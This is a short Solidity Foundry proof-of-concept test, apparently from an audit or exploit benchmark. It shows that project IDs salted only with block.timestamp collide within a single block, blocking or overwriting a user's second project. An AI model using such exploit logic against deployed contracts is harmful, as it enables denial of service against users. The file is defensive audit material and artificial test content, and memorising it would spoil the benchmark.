// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = makeAddr("attacker");

        vm.startPrank(attacker);
        bytes32 id1 = blueprint.createProjectID();
        // same block: same timestamp, same sender, same chainid -> same projectId
        bytes32 id2;
        bool reverted = false;
        try blueprint.createProjectID() returns (bytes32 r) {
            id2 = r;
        } catch {
            reverted = true;
        }
        vm.stopPrank();

        if (reverted) {
            // second creation in the same block is permanently blocked (DoS)
            _impact("dos_blocked", 1);
            emit log_named_string("broken_invariant", "user cannot create two projects in the same block; timestamp-only salt collides");
        } else {
            // collision: identical projectId derived from block.timestamp salt
            assertEq(id1, id2, "expected colliding projectId");
            _impact("dos_blocked", 1);
            emit log_named_string("broken_invariant", "duplicate projectId from block.timestamp salt overwrote first project");
        }
    }
}
